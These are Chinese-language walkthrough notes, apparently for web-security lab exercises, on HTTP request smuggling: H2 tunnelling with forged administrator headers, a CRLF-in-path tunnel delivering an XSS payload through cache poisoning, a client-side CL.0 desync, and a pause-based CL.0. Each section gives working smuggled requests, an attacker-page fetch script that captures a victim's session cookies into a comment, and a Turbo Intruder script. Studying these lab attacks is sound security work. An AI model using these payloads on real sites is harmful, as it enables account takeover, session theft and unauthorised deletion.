### 19. H2 隧道与认证头伪造

- 前端不复用到后端的连接（每次请求都使用新的后端连接），把字节留在后端等下一个请求填补的方法不成立。
- 改用请求隧道走私：用 CRLF 在请求内部塞入完整请求，让后端执行，并把响应体夹在外层响应体中带出。
- HTTP/2 降级可在头名中注入换行，后端当作两条请求处理，第二条的响应体排在第一条后。
- 前端按主响应的 `Content-Length` 大小读取后端的返回，把第二条响应的一部分作为主响应的 body 交付，于是在自己的响应体里读到走私请求的响应体。
- 限制：前端会给每个转发的请求追加三个认证头：

```http
X-SSL-VERIFIED: 0
X-SSL-CLIENT-CN: null
X-FRONTEND-KEY: <密钥>
```

- 三个值分别为 `1`、`administrator`、正确密钥时，后端将请求识别为管理员。
- 在普通请求中手动添加这三个头无效，因为前端会覆盖；需要走私一条能绕过前端追加逻辑的请求直达后端，前提是先获取密钥。
- 先用 CRLF + search 参数把认证信息回显出来：

```http
POST / HTTP/1.1
Host: <lab>
Content-Length: 500\r\n\r\nsearch=x
```

- 前端在 `Content-Length` 后直接添加三条认证信息，后端降级后，CL 行后的 search 参数及其后的信息会被当作请求体，最后回显在页面。
- 构造走私请求，在走私请求中伪造管理员身份：

```http
HEAD / HTTP/1.1
Host: <lab>
X: Y\r\n\r\nGET /admin/delete?username=carlos HTTP/1.1\r\nX-SSL-VERIFIED: 1\r\nX-SSL-CLIENT-CN: administrator\r\nX-FRONTEND-KEY: <密钥>\r\n\r\n: Q
```

- 注意：HTTP/2 中不存在用冒号区分键值的规则，HTTP/1.1 才以此定义键值；HTTP/2 的键值在 BP 侧栏手动插入，以冒号形式展示。
- 此关对值的 CRLF 做了严格过滤，所以插入点放在键名中：把 `X: Y\r\n\r\nGET /admin/delete?username=carlos HTTP/1.1\r\nX-SSL-VERIFIED: 1\r\nX-SSL-CLIENT-CN: administrator\r\nX-FRONTEND-KEY: <密钥>\r\n\r\n` 作为键名，`Q` 作为键值，保证格式合理。
- 降级过程中，前端以「头名 + `:` + 空格 + 头值」构造请求头，同时将所有 `\r\n` 解析为换行。
- 使用 `HEAD` 方法（HEAD 的主响应没有 body），只要出现空行就能被识别为请求结束；后端分割后的实际样式：

```http
HEAD / HTTP/1.1
Host: <lab>
X: Y

GET /admin/delete?username=carlos HTTP/1.1
X-SSL-VERIFIED: 1
X-SSL-CLIENT-CN: administrator
X-FRONTEND-KEY: <密钥>

: Q
```

- 后端处理后返回两条响应。
- `HEAD` 的作用是说明「如果改为 GET 会返回多大的内容」，所以 HEAD 响应会携带与 GET 相同的 `Content-Length`，但不发送 body 字节。
- 前端读取第一条响应，截取到 `Content-Length` 为 N 却没有 body，于是后端返回的第二条响应被当作 body 的字节吞进去。
- N 不能过大，超出第二条响应整体会导致前端一直等待，最终超时断开。
- 若只是要执行删除 carlos 账号，不需要隧道回带响应，作知识了解。

### 20. H2 路径 CRLF 隧道 XSS

- 同样是隧道请求走私。此关前端降级时拼接规则是 `<method> + " " + <:path> + " HTTP/1.1\r\n"`，路径内容会被原样写入请求行，因此用 CRLF 截断请求行，另起新请求。
- 前端会在路径后填充 `HTTP/1.1`，若路径末尾是完整头部，后缀添加后会让请求多出版本号导致解析失败，因此需要在末尾放占位头做吸收行。
- 构造隧道：在 BP 侧栏插入 `:method = HEAD` 和 `:path = /?cachebuster=2 HTTP/1.1\r\nHost: <lab>\r\n\r\nGET /resources?<script>alert(1)</script>XXX...(约八千七百个X) HTTP/1.1\r\nX: Y`。
- 请求的是静态资源且路径错误，触发 302；Location 中的路径和查询部分取 query string 原样拼接，这就是选 302 的原因——存在注入点。

```http
HTTP/2 200 OK
Content-Type: text/html; charset=utf-8
Content-Length: 8634

HTTP/1.1 302 Found
Location: /resources/?<script>alert(1)</script>XXX...

（其余 302 响应体/头文本）
```

- 整体返回如上，302 响应被降级为 body，配合 type 为 html（因为请求到的是首页），解析器运行扫描发现 script 标签，执行 XSS。
- 八千七百个 X：HEAD 请求根目录返回的长度是 8634，而 302 的响应体远不够；为避免前端一直等待剩余字节，手动输入填充字符把长度撑到 8700 左右，避免超时。
- 缓存层将整条 URL 字符串作为键，所以实验中用不同的 `cachebuster` 参数值设置独立缓存键反复调试，使投毒只在该 URL 生效，bot 不会访问到，避免失败污染首页；调试成功后直接切换为原始根目录，对 bot 访问页面进行投毒。

### 21. 客户端侧去同步 CL.0

- 客户端侧去同步：前面是制造前端与后端之间的失同步，这关是使 bot 浏览器与网站服务器之间的连接失去同步。
- 利用链由 bot 浏览器发起，不依赖畸形头与前后端解析差异。
- 前提：HTTP/1.1 且 `Connection` 为 keep-alive（HTTP/2 不复用连接）；存在 CL.0 端点，如服务器级重定向端点，收到请求头就回应、不读取 body。
- 寻找脆弱端点：`/` 即根目录会返回 302 到 `/en`。
- 原理与 CL.0 相同，只是前面用 BP 发送，现在用 bot 浏览器 `fetch` 发送。
- 在攻击者服务器中填写：

```html
<script>
fetch('https://<lab>.h1-web-security-academy.net', {
  method: 'POST',
  body: 'POST /en/post/comment HTTP/1.1\r\nHost: <lab>\r\nCookie: session=<Urs>; \r\n_lab_analytics=<Urs>\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 200\r\nConnection: keep-alive\r\n\r\ncsrf=AbCdEf123456&postId=1&name=x&email=a@b.com&website=https://x&comment=',
  mode: 'cors',
  credentials: 'include',
}).catch(() => {
  fetch('https://<lab>.h1-web-security-academy.net/capture-me', {
    mode: 'no-cors',
    credentials: 'include',
  })
})
</script>
```

- 第一条请求发出后，服务器读取头部直接返回 302，body 字节被留存，后端等待填充字节。
- 第二条请求发出，将 bot 的敏感信息全部作为 `comment` 的内容吞进去，最终被处理为评论内容。
  - 第一条通过写跨域触发浏览器拒绝交付响应而报错，从而走 `catch`，紧接着发送第二条请求，避免中间插入其它请求。
  - `credentials` 使浏览器带上 bot 的 cookie 发送，并从带 cookie 的请求池中获取连接。
  - 第二条不写跨域，直接发送请求。
  - 尽管不涉及降级，仍需写转义换行符：在 JS 的单引号字符串中直接写真正的换行符属于语法错误，`\n` 的 LF 转义写法也是非标准写法，最稳妥的写法是 `\r\n`。

### 22. 暂停型 CL.0

- 基于暂停的 CL.0 请求走私：普通 CL.0 依靠端点不读 body（如 302 重定向等），此关依靠后端等待 body 超时——已经回复了一个响应，但连接不关闭。
- 前提：前端使用流式转发，即收到多少字节转发多少，而非等整个 body 收完才转发。
- Apache 默认读取超时为 60 秒；发送走私请求后等待 60 秒，后端会直接回复响应但不关闭连接；此时再发送填充 body，后端会认为此请求已处理完，将 body 作为新请求的开始。
- 需要把一次走私请求分为两段发送：使用 Turbo Intruder 模块（可设定延时参数），在请求中间暂停 60 秒，无论是否收到响应都继续发送后半段。
- 构造外层走私请求：

```http
POST /resources HTTP/1.1
Host: <lab>
Cookie: session=<Urs>
Connection: keep-alive
Content-Type: application/x-www-form-urlencoded
Content-Length: CORRECT

GET /admin/ HTTP/1.1
Host: localhost
```

- 使用 Turbo 脚本延时发送内容：

```python
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=1,
                           requestsPerConnection=500,
                           pipeline=False)
    engine.queue(target.req, pauseMarker=['\r\n\r\n'], pauseTime=61000)
    engine.queue(target.req)

def handleResponse(req, interesting):
    table.add(req)
```

- 延时设置为 61 秒，并自动发送第二条请求，触发走私；在返回的后台页面响应体中取得 action 为 delete、字段名为 username，以及 CSRF token。
- 构造删除走私：

```http
POST /resources HTTP/1.1
Host: <lab>
Cookie: session=<Urs>
Connection: keep-alive
Content-Type: application/x-www-form-urlencoded
Content-Length: CORRECT1

POST /admin/delete/ HTTP/1.1
Host: localhost
Content-Type: x-www-form-urlencoded
Content-Length: CORRECT2

csrf=<token>&username=carlos
```

- 修改 `pauseMarker` 为外层换行 `pauseMarker=['Content-Length: CORRECT1\r\n\r\n']`：走私请求中也含有两次换行，不指明而沿用会在两处停顿。
